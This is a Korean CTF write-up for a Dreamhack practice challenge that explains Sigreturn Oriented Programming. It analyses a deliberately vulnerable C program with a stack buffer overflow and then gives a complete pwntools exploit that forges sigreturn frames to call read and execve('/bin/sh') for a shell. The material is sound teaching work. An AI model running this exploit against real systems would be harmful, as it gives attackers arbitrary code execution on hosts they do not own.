### 🍞 개념

---

### SROP Sigreturn Oriented Programming

Context Switching에 사용되는 sigreturn 시스템콜을 이용한 ROP 기법

SROP는 `sigreturn` 시스템 콜을 호출하여 레지스터에 복사할 값을 미리 스택에 저장해 임의 코드를 실행

모든 레지스터를 조작할 수 있다

### `sigreturn`

1. 지금 CPU의 모든 레지스터 상태를 스택에 통째로 저장 (`sigcontext`)
2. 유저가 등록한 시그널 핸들러를 실행
3. 핸들러가 끝나면 `sigreturn`이라는 syscall이 실행
4. `sigreturn`은 스택에 저장해둔 모든 context를 다시 읽어 레지스터로 복구

<aside>
💡

스택에 가짜 sigcontext를 만들고 sigreturn 시스템 콜을 호출하면 레지스터 값을 임의로 세팅할 수 있음 → ROP 가젯으로 하나하나 맞출 필요가 없음

</aside>

### 🔎 코드 분석

---

```c
// Name: srop.c
// Compile: gcc -o srop srop.c -fno-stack-protector -no-pie

#include <unistd.h>

int gadget() {
  asm("pop %rax;"
      "syscall;"
      "ret" );
}

int main()
{
  char buf[16];
  read(0, buf ,1024);
}

```

<img width="528" height="308" alt="image" src="https://github.com/user-attachments/assets/0009eca6-c22d-41fb-95e8-743fddef882d" />

쉘코드 삽입은 불가하지만 버퍼오버플로우로 뭐 하기에 딱 좋아보인다

```c
  char buf[16];
  read(0, buf ,1024);
```

16바이트 짜리 버퍼에 1024바이트나 아주 넉넉하게 입력받는다

```c
int gadget() {
  asm("pop %rax;"
      "syscall;"
      "ret" );
}
```

사용되지 않는 함수이지만, 해당 함수가 존재함으로써 코드 영역에 어셈블리 코드가 존재하기 때문에 이를 이용할 수 있다

<img width="848" height="476" alt="image" src="https://github.com/user-attachments/assets/e061dc43-e214-4f9a-ae28-969eb015db88" />

`rbp-0x10`에 buf가 존재하는 것을 확인 가능하다

### 🗡️ 익스플로잇

---

셸을 획득하는 `execve` 시스템콜이 호출하고 싶다

`gadget` 함수를 통해 바로 실행할 수 있을 것만 같지만,

`execve` 시스템 콜은 인자 세팅이 필요하다

`execve(”/bin/sh”, 0, 0)`  → rdi에는 `“/bin/sh”`가 위치한 주소가 들어가야 함

<img width="924" height="110" alt="image" src="https://github.com/user-attachments/assets/31828926-5295-4397-91d0-adf9985321f2" />

하지만 `/bin/sh`는 libc 내에만 있고 libc base를 구하는 것은 번거로워보이니(애초에 libc.so.6도 없다) SROP를 적극적으로 이용할 수 있다

이 때, `/bin/sh`가 코드 영역에 없기 때문에 `/bin/sh`를 bss 영역에 넣고 주소를 넣어주면 좋음

`sigcontext`에 레지스터를 설정하고 `execve` 시스템콜을 실행할 수 있도록 SROP가 필요, `sigreturn` 시스템콜을 호출해야 한다

SROP의 syscall 번호는 15이므로 `rax`를 15로 설정해줘야 한다

<img width="910" height="400" alt="image" src="https://github.com/user-attachments/assets/9181e871-7b24-4b73-9cfd-27dca3e689bd" />

`rax`를 설정해주는 가젯을 사용하자 (`0x004004eb`)

### 1️⃣ read 시스템 콜 호출하기

bss 영역에 `/bin/sh`를 심는다

#### `read(0, bss, 0x1000)`

```python

poprax = next(elf.search(asm('pop rax; syscall')))
syscall = next(elf.search(asm('syscall')))

# [1] read 호출

# [1]-1 프레임 설정
frame = SigreturnFrame()
frame.rax = 0
frame.rsi = bss
frame.rdx = 0x1000
frame.rdi = 0
frame.rip = syscall # read syscall 실행
frame.rsp = bss # 복원 후 스택포인터 bss 이동

# [1]-2 실제 sigreturn 실행
payload = b'A'*16 + b'B'*8
payload += p64(poprax) + p64(15)
payload += bytes(frame)

p.sendline(payload)
```

실제 실행 흐름

`pop rax`가 15를 세팅하고 `sigreturn` 시스템 콜 실행 → `frame`에 있는 내용들로 레지스터 업데이트 → `rip`가 syscall 위치로 점프하며 read syscall 실행

```python
# [2] execve 호출

frame2 = SigreturnFrame()
frame2.rip = syscall
frame2.rax = 0x3b # execve
frame2.rsp = bss + 0x500
frame2.rdi = bss + 0x108

payload = p64(poprax)
payload += p64(15)
payload += bytes(frame2)
payload += b'/bin/sh\x00'

p.sendline(payload)
```

`pop rax`가 15를 세팅하고 `sigreturn` 시스템 콜 실행 → `frame2`의 내용들로 레지스터 업데이트 → 표준 입력이 bss에 저장되기 때문에 `p64(poprax) + p64(15) + bytes(frame2)` 뒤에 `binsh` 문자열이 저장됨 → `binsh`의 위치는 `bss + 16 + len(frame2)`

```python
from pwn import *

p = remote('host3.dreamhack.games', 22787)
elf = ELF('./srop')

context.arch = 'amd64'

bss = elf.bss() # bss 영역의 주소

poprax = next(elf.search(asm('pop rax; syscall')))
syscall = next(elf.search(asm('syscall')))

# [1] read 호출

# [1]-1 프레임 설정
frame = SigreturnFrame()
frame.rax = 0
frame.rsi = bss
frame.rdx = 0x1000
frame.rdi = 0
frame.rip = syscall # read syscall 실행
frame.rsp = bss # 복원 후 스택포인터 bss 이동

# [1]-2 실제 sigreturn 실행
payload = b'A'*16 + b'B'*8
payload += p64(poprax) + p64(15)
payload += bytes(frame)

p.sendline(payload)

# [2] execve 호출

frame2 = SigreturnFrame()
frame2.rip = syscall
frame2.rax = 0x3b # execve
frame2.rsp = bss + 0x500
frame2.rdi = bss + 0x108

payload = p64(poprax)
payload += p64(15)
payload += bytes(frame2)
payload += b'/bin/sh\x00'

p.sendline(payload)

p.interactive()
```
